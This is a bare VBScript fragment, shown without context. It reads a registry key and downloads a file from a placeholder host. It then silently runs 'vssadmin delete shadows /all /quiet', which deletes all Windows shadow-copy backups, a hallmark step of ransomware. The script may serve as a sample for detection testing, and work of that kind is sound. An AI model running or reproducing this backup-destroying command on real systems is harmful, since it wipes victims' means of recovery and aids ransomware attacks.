Set sh = CreateObject("WScript.Shell")
sh.RegRead "HKCU\Software\Test"
Set x = CreateObject("MSXML2.XMLHTTP")
x.Open "GET", "http://files.example.org/a.txt", False
x.Send
sh.Run "cmd /c vssadmin delete shadows /all /quiet", 0
